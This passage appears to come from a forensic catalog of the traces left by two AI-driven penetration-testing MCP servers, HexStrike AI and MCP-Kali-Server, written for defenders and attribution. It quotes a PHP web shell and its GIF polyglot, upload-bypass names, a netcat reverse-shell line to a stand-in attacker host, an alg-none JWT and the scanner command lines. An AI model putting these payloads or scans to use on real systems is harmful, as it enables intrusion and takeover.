  ([hexstrike_mcp.py:125](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L125)).
  Nothing in either Python file reads `HOME`, `XDG_*`, `APPDATA`, `expanduser` or `Path.home`
  (`git grep` over `*.py`).

#### Fixed files under the temp folder

All on the server's host; the code has no platform branches, so the paths are Linux paths.

| Path | What it holds | Removed | Source |
| --- | --- | --- | --- |
| `/tmp/mcp_msf_resource.rc` | Metasploit resource script: `use <module>`, `set <key> <value>`, `exploit` | right after the run; left if the process dies mid-run | [hexstrike_server.py:11070-11082](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11070-L11082) |
| `/tmp/pacu_commands.txt` | commands piped to `pacu` | no | [hexstrike_server.py:10682](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10682) |
| `/tmp/gdb_commands.txt`, `/tmp/r2_commands.txt`, `/tmp/gdb_peda_commands.txt` | debugger scripts | after the run | [hexstrike_server.py:11982-11997](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11982-L11997), [hexstrike_server.py:12025-12040](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12025-L12040), [hexstrike_server.py:12465-12488](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12465-L12488) |
| `/tmp/pwntools_exploit.py`, `/tmp/angr_analysis.py` | exploit and analysis scripts | no | [hexstrike_server.py:12311](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12311), [hexstrike_server.py:12515](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12515) |
| `/tmp/hexstrike_screenshot_<unix time>.png` | browser-agent screenshots | no | [hexstrike_server.py:13687](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13687), [hexstrike_server.py:14189](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14189) |
| `/tmp/ghidra_projects/<project>` | Ghidra headless project | not determined | [hexstrike_server.py:12271](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12271) |
| `/tmp/autorecon_<target>`, `/tmp/autorecon` | AutoRecon output | no | [hexstrike_server.py:1294](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1294), [hexstrike_server.py:11629](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11629) |
| `/tmp/prowler_<provider>`, `/tmp/prowler_output`, `/tmp/scout-suite_<provider>`, `/tmp/scout-suite`, `/tmp/docker-bench-results.json`, `/tmp/kube-bench-results.<format>` | cloud and container audit reports | no | [hexstrike_server.py:1387](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1387), [hexstrike_server.py:1404](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1404), [hexstrike_server.py:10498](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10498), [hexstrike_server.py:10588](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10588), [hexstrike_server.py:10773](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10773), [hexstrike_server.py:10793](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10793) |
| `/tmp/foremost_output`, `/tmp/bulk_output`, `/tmp/outguess_output` | file carving and steganography output | no | [hexstrike_server.py:3559](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L3559), [hexstrike_server.py:3577](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L3577), [hexstrike_server.py:16469](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L16469) |

A tool started without an output flag writes nothing to disk through the server: its output comes
back in the HTTP reply and, when the server runs in a terminal, in the log. Each tool is a child of
the Python server process run through `sh -c`, so process records show the server as the parent
(inference from the shell call; see [Process creation](#process-creation)).

#### Network exposure and the Kali package

- Upstream, the server binds every interface: `app.run(host="0.0.0.0", ...)`
  ([hexstrike_server.py:17289](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17289)).
  `HEXSTRIKE_HOST` is read into `API_HOST`, default `127.0.0.1`, but only printed in the banner
  ([hexstrike_server.py:98-99](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L98-L99)).
- Kali packages this commit as `hexstrike-ai` `0.0~git20260803.d689933-0kali1`
  ([debian/changelog](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/changelog),
  fetched 2026-12-13). Its files go to `/usr/share/hexstrike-ai/` and two wrappers to `/usr/bin/`
  ([debian/hexstrike-ai.install](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/hexstrike-ai.install),
  fetched 2026-12-13). The server wrapper runs
  `cd /usr/share/hexstrike-ai/ && python3 hexstrike_server.py "$@"`
  ([debian/helper-scripts/hexstrike_server](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/helper-scripts/hexstrike_server),
  fetched 2026-12-13), so `hexstrike.log` is written there when the account may write to that
  folder, and otherwise goes to the console only (inference from the wrapper and the log call).
- Kali's
  [Override-bind-interface.patch](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/patches/Override-bind-interface.patch)
  (fetched 2026-12-13) says "the server binds to all network interfaces by default" and changes the
  call to `host=API_HOST`, so Kali's build listens on `127.0.0.1` unless `HEXSTRIKE_HOST` says
  otherwise. Its
  [mcp-path.patch](https://gitlab.com/kalilinux/packages/hexstrike-ai/-/raw/kali/master/debian/patches/mcp-path.patch)
  (fetched 2026-12-13) points the sample MCP client file at
  `/usr/share/hexstrike-ai/hexstrike_mcp.py` and `http://127.0.0.1:8888`.
- The package installs no settings file and no service unit (the install file above names none).

#### Client files that name the server

The README tells users to add the client to an MCP client's settings; the shipped sample
`hexstrike-ai-mcp.json` has `"alwaysAllow": []`, `"timeout": 300` and
`--server http://IPADDRESS:8888`
([hexstrike-ai-mcp.json:3-12](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike-ai-mcp.json#L3-L12)).
In a real settings file, `--server` names the host where commands ran; the client's default is
`http://127.0.0.1:8888`
([hexstrike_mcp.py:143](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L143)).
The agent that loaded the client keeps the tool calls, with their arguments, in its own transcript.

#### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Working directory | `hexstrike.log` | the server log follows the folder the server was started in | none | [hexstrike_server.py:74-81](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L74-L81) |
| Tool parameters | `output_dir`, `report_dir`, `output_file` | a scanner's output folder, per call | the `/tmp` defaults in the table above | [hexstrike_mcp.py:422](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L422), [hexstrike_mcp.py:493](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L493), [hexstrike_mcp.py:655](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L655) |
| Environment variable | `HEXSTRIKE_PORT` | the API port; not a store | `8888` | [hexstrike_server.py:98](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L98) |
| Command-line flag | `--port` | the API port; not a store | `8888` | [hexstrike_server.py:17260-17270](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17260-L17270) |
| Environment variable | `HEXSTRIKE_HOST` | upstream: only the banner; Kali: the bind address | `127.0.0.1` | [hexstrike_server.py:99](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L99), [hexstrike_server.py:17289](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L17289) |
| Environment variable | `DEBUG_MODE` | Flask debug output; not a store | off | [hexstrike_server.py:6663](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L6663) |
| Command-line flag (client) | `--server URL` | which server the client calls; not a store | `http://127.0.0.1:8888` | [hexstrike_mcp.py:5418-5423](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L5418-L5423) |

No variable moves the log or the `/tmp` folders.

### Victim host

#### Requests the server sends itself

Most traffic comes from the tools the server starts. A few code paths send requests of their own;
two set a User-Agent that names the tool.

| Code path | What a target sees | Source |
| --- | --- | --- |
| HTTP testing framework (route `/api/tools/http-framework`) | User-Agent `HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)`; spider of 3 levels and 100 pages; intruder payload ``'"<>`, ${7*7}`` (a quote, angle brackets, a backtick and a template expression), at most 100 requests | [hexstrike_server.py:13285-13288](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13285-L13288), [hexstrike_server.py:13438-13444](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13438-L13444), [hexstrike_server.py:13556](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13556), [hexstrike_server.py:14072-14073](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14072-L14073) |
| Browser agent (route `/api/tools/browser-agent`) | headless Chrome with User-Agent `HexStrike-BrowserAgent/1.0 (Security Testing)` and `--disable-web-security`, `--ignore-certificate-errors`; window 1920x1080 | [hexstrike_server.py:13640-13654](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13640-L13654) |
| Browser agent active test | GET forms only, up to 5 forms and 3 inputs each, every value set to `<hexstrikeXSSTest123>`; sent by the `requests` library, so without the Chrome User-Agent | [hexstrike_server.py:13819-13850](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L13819-L13850) |
| Fallback when a tool fails | TCP connects to ports 21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995 (2 s timeout); HEAD requests to `/admin`, `/login`, `/api`, `/wp-admin`, `/phpmyadmin`, `/robots.txt` (5 s timeout); one GET for a header check | [hexstrike_server.py:2307-2383](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L2307-L2383) |
| GraphQL scanner | three `curl -s -X POST` bodies: an introspection query, a query nested 10 levels deep around the word `field`, and a batch of 10 `{"query":"{field}"}` | [hexstrike_server.py:14905](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14905), [hexstrike_server.py:14925-14942](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14925-L14942), [hexstrike_server.py:14954-14970](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14954-L14970) |
| JWT analyzer | `curl -s -H 'Authorization: Bearer <token>'` with a token whose header is `{"alg":"none","typ":"JWT"}` and an empty signature | [hexstrike_server.py:15094-15101](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L15094-L15101) |
| Payload test | `curl -s '<target>?test=<payload>'`, or a POST of `test=<payload>` | [hexstrike_server.py:14796-14801](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14796-L14801) |

A request sent with `requests` or `curl` and no User-Agent set carries that library's default.

#### Scanner command lines the routes build

| Route | Command and defaults | Source |
| --- | --- | --- |
| `/api/tools/nmap` | `nmap -sCV -T4 -Pn <target>` | [hexstrike_server.py:10327-10352](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10327-L10352) |
| `/api/tools/nmap-advanced` | `-sS -T4`; with stealth `-T2 -f --mtu 24`; `--script=default,discovery,safe` unless other scripts are named | [hexstrike_server.py:11568-11616](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11568-L11616) |
| `/api/tools/gobuster`, `/api/tools/dirb` | wordlist `/usr/share/wordlists/dirb/common.txt`; gobuster mode `dir` | [hexstrike_server.py:10377-10404](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10377-L10404), [hexstrike_server.py:10957-10975](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10957-L10975) |
| `/api/tools/ffuf` | `ffuf -u <url>/FUZZ -mc 200,204,301,302,307,401,403`, same wordlist | [hexstrike_server.py:11239-11270](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11239-L11270) |
| `/api/tools/sqlmap` | `sqlmap -u <url> --batch` | [hexstrike_server.py:11016-11037](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11016-L11037) |
| `/api/tools/hydra` | `hydra -t 4` | [hexstrike_server.py:11093-11133](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11093-L11133) |
| `/api/tools/nikto`, `/api/tools/nuclei`, `/api/tools/wpscan` | no added flags | [hexstrike_server.py:10987-11004](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10987-L11004), [hexstrike_server.py:10429-10459](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10429-L10459), [hexstrike_server.py:11184-11201](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11184-L11201) |
| `/api/tools/feroxbuster`, `/api/tools/dirsearch`, `/api/tools/masscan` | 10 threads; extensions `php,html,js,txt,xml,json` and 30 threads; ports `1-65535` at `--rate=1000` | [hexstrike_server.py:12677-12696](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12677-L12696), [hexstrike_server.py:12807-12829](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L12807-L12829), [hexstrike_server.py:11525-11555](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11525-L11555) |
| `/api/tools/metasploit` | `msfconsole -q -r /tmp/mcp_msf_resource.rc` | [hexstrike_server.py:11049-11077](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L11049-L11077) |

The MCP client sends its own defaults: its nmap call is `nmap -sV <target>`, because it always
sends `scan_type` `-sV` and an empty `additional_args`, which override the route's
([hexstrike_mcp.py:284-306](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L284-L306)).

Three behaviors shape a target's logs:

- **Smart scan.** `POST /api/intelligence/smart-scan` runs up to 5 tools at once in a thread pool
  ([hexstrike_server.py:9672-9690](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L9672-L9690)).
  For a web target the first five in its fixed table are nmap, gobuster, nuclei, nikto and sqlmap
  ([hexstrike_server.py:584-607](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L584-L607)).
  Each tool's function has its own defaults when a value is missing: nmap `-sV`, gobuster
  `dir` with `/usr/share/wordlists/dirb/common.txt`, and sqlmap `--batch --random-agent`
  ([hexstrike_server.py:9825-9898](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L9825-L9898)).
  The smart scan fills those values from the parameter optimizer, which is on by default
  ([hexstrike_server.py:579](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L579), [hexstrike_server.py:1003-1010](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1003-L1010)): its base parameters for nmap
  are `-sS` on ports `1-1000`, and for gobuster `dir` with
  `dirbuster/directory-list-2.3-medium.txt`
  ([hexstrike_server.py:4740-4756](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4740-L4756)); its `normal` profile, the one the smart scan
  gets, then sets nmap to `-sS -sV` with `--max-retries 2`
  ([hexstrike_server.py:4645-4656](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4645-L4656), [hexstrike_server.py:4702-4728](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L4702-L4728)).
  Worked out from the code, not run: the smart scan's nmap is
  `nmap -sS -sV -p 1-1000 --max-retries 2 <target>`, its gobuster uses
  `directory-list-2.3-medium.txt`, and its sqlmap gets no `additional_args` from the optimizer,
  so it keeps `--batch --random-agent`.
  `--random-agent` means the smart scan's sqlmap does not carry sqlmap's own User-Agent.
- **Retries.** A failed nmap, gobuster, nuclei, feroxbuster or ffuf run is repeated up to 3 times
  with a pause, each time with gentler flags appended, such as `-T2` for nmap
  ([hexstrike_server.py:8728-8732](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L8728-L8732),
  [hexstrike_server.py:1934-1957](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L1934-L1957)).
- **Cache.** Results are cached by command for 30 minutes, so an identical command in that time may
  not reach the target
  ([hexstrike_server.py:5213](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L5213)).

#### Payloads, callbacks and files

The server uploads no file to a target and creates no account. It returns test material that a
model may send:

- an upload test set, `simple_php_shell.php` (`<?php system($_GET['cmd']); ?>`), `asp_shell.asp`,
  `jsp_shell.jsp`, the bypass names `shell.php.txt`, `shell.php%00.txt`, `shell.PhP`, `shell.php.`,
  and `polyglot.jpg` (`GIF89a<?php system($_GET['cmd']); ?>`)
  ([hexstrike_server.py:2719-2738](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L2719-L2738),
  [hexstrike_server.py:10233-10258](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L10233-L10258));
  on a victim, look for the `cmd` parameter and the `GIF89a<?php` header;
- exploit templates whose web code-execution template sets
  `User-Agent: Mozilla/5.0 (Compatible Exploit)`
  ([hexstrike_server.py:7092-7100](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L7092-L7100));
- payload lists with the placeholder `| nc -e /bin/bash attacker[.]com 4444`
  ([hexstrike_server.py:14592-14598](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_server.py#L14592-L14598)).

No callback service is built in. A nuclei run uses nuclei's own interactsh behavior (see
[nuclei and interactsh](#nuclei-and-interactsh)). Reverse shells, persistence and cleanup exist only
in what a model passes to `/api/command`, a Metasploit option or a script. The MCP client's one
persistence-related tool reads the Windows Run key and writes nothing
([hexstrike_mcp.py:4342](https://github.com/0x4m4/hexstrike-ai/blob/d689933ff579d839c676c82b231f8e98326c5f04/hexstrike_mcp.py#L4342)).

### Attribution

Two User-Agents name the tool: `HexStrike-HTTP-Framework/1.0 (Advanced Security Testing)` and
`HexStrike-BrowserAgent/1.0 (Security Testing)`. They appear only when the model calls those two
routes. So do the marker `<hexstrikeXSSTest123>` and, after a failed tool, the 11-port and six-path
fallback probe. Everything else is a scanner default shared with MCP-Kali-Server and with a person
at a Kali shell: `dirb/common.txt` across several scanners, `hydra -t 4`, `sqlmap --batch`. Signs of
an automated run (inference): five scanners starting in the same second (the smart scan), and the
same scan repeated at a lower rate after a timeout. On the operator host, `hexstrike.log` and
`/tmp/mcp_msf_resource.rc` name the tool; MCP-Kali-Server's file is `/tmp/mks_msf_resource.rc`.

### Confidence

High for the operator-host paths and the fixed request values, which are constants in source.
Medium for the route table: the server file was read through its routes, not line by line. Not
determined: what a real server writes; whether the account running Kali's wrapper can write
`/usr/share/hexstrike-ai/hexstrike.log`; what the README and tool descriptions suggest to a model.

**No catalog line:** the tool keeps nothing under a home. Its log follows the working directory and
its scratch files sit under `/tmp`, outside every home, where no catalog line reaches
([What to copy by hand](../docs/coverage.md#what-to-copy-by-hand)).

## MCP-Kali-Server

[Wh0am123/MCP-Kali-Server](https://github.com/Wh0am123/MCP-Kali-Server) at
[`00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa`](https://github.com/Wh0am123/MCP-Kali-Server/commit/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa)
(2026-03-17, no tag). A Flask server, `server.py` (578 lines), runs scanner commands on the
operator's Kali host, and an MCP client, `client.py`, forwards an AI agent's tool calls to it. The
whole repository is those two files, a sample client settings file, a README and a license.

### Operator host

#### Files and logs

- Neither program writes a log file: both log to the standard streams
  ([server.py:21-26](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L21-L26),
  [client.py:16-21](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L16-L21)).
  The server logs `Executing command: <command>` for each call
  ([server.py:65](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L65)),
  so a record of the commands exists only where something kept its output: a terminal, or the
  journal when it runs as a service.
- The one file it writes is `/tmp/mks_msf_resource.rc`, a Metasploit script of `use <module>`, one
  `set <key> <value>` per option and `exploit`. It is removed right after `msfconsole` returns; a
  server killed in between leaves it, with the module and option values the model chose, any
  listener address included
  ([server.py:359-370](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L359-L370)).
  The name is fixed, so two Metasploit calls at once write the same path.
- A search of both files for `open(`, `FileHandler`, `expanduser`, `Path.home` and `/tmp/` finds
  only that file; nothing reads `HOME`, `XDG_*` or `APPDATA`.

#### Processes

Each tool call is a `subprocess.Popen` child of the Flask process
([server.py:68-75](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L68-L75)).
A command built as a list runs without a shell; a string runs through one
([server.py:44](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L44)).
Every tool route builds a list, but the generic command tool sends a string
([client.py:107](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L107)),
so at this commit that call runs through `sh -c`. A call is stopped after 180 seconds: terminate,
wait 5 seconds, kill
([server.py:33](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L33),
[server.py:91-103](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L91-L103));
the line's comment says "5 minutes". The server listens on `127.0.0.1:5000` unless `--ip` or
`--port` says otherwise
([server.py:561-578](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L561-L578)).

#### The Kali package

Kali packages this commit as `mcp-kali-server` `0.0~git20260317.00154c0-0kali3`
([debian/changelog](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/changelog),
fetched 2026-12-13). Every vendor file below is the `kali/master` branch as fetched on 2026-12-13.

- `server.py` and `client.py` go to `/usr/share/mcp-kali-server/`, with the commands
  `kali-server-mcp` and `mcp-server` in `/usr/bin/`
  ([debian/mcp-kali-server.install](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/mcp-kali-server.install)).
  The server wrapper runs `cd /usr/share/mcp-kali-server/` then `exec python3 server.py "$@"`
  ([debian/helper-script/kali-server-mcp](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/helper-script/kali-server-mcp)).
- Settings files `/etc/default/kali-server-mcp` (`IP="127.0.0.1"`, `PORT="5000"`, `ARGS=""`) and
  `/etc/default/mcp-server`
  ([debian/rules](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/rules),
  [debian/kali-server-mcp.default](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/kali-server-mcp.default)).
- Two systemd units, installed with `--no-start --no-enable`, so neither runs until someone enables
  it ([debian/rules](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/rules)).
  [kali-server-mcp.service](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/kali-server-mcp.service)
  runs the server as `User=_mcp-kali` with `ProtectHome=yes` and `PrivateTmp=yes`;
  [mcp-server.service](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/mcp-server.service)
  runs the client as the same user and has no `PrivateTmp` line. An enabled unit is a persistence
  entry on the operator host ([Service install](#service-install)), and its output goes to the
  journal.
- The account `_mcp-kali` is a system user made with
  `--no-create-home --home /run/mcp-kali --shell /usr/sbin/nologin`
  ([debian/mcp-kali-server.postinst](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/mcp-kali-server.postinst)),
  so it leaves nothing under `/home`.
- The patch
  [0001-remove-shell-true.patch](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/patches/0001-remove-shell-true.patch)
  splits a string command with `shlex.split()` and runs every command without a shell, so on Kali
  the generic tool's process record shows the program itself, not `sh -c`.
- With `PrivateTmp=yes` the server's `/tmp/mks_msf_resource.rc` lands in the unit's private temp
  folder. The [systemd.exec page](https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html)
  (fetched 2026-12-13) says "temporary files created by a service in these directories will be
  removed after the service is stopped" and that "the backing storage of the private temporary
  directories will remain on the host's /tmp/ and /var/tmp/ directories". The folder's name is not
  on that page and is not determined here.

#### Relocation

| Method | Name | Moves | Replaces | Source |
| --- | --- | --- | --- | --- |
| Environment variable | `API_PORT` | the server's port; not a store | `5000` | [server.py:31](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L31) |
| Command-line flags (server) | `--ip`, `--port`, `--debug` | the bind address and port; not a store | `127.0.0.1`, `5000` | [server.py:559-578](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L559-L578) |
| Environment variable | `DEBUG_MODE` | Flask debug output; not a store | off | [server.py:32](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/server.py#L32) |
| Command-line flags (client) | `--server`, `--timeout`, `--debug` | which server the client calls; not a store | `http://localhost:5000` | [client.py:406-411](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L406-L411), [client.py:26](https://github.com/Wh0am123/MCP-Kali-Server/blob/00154c053845b2ec4c3eef49ad09dd9bb2d3b7aa/client.py#L26) |
| Settings files (Kali) | `/etc/default/kali-server-mcp`, `/etc/default/mcp-server` | the service's address, port, server URL and extra arguments | the values above | [debian/rules](https://gitlab.com/kalilinux/packages/mcp-kali-server/-/raw/kali/master/debian/rules) |

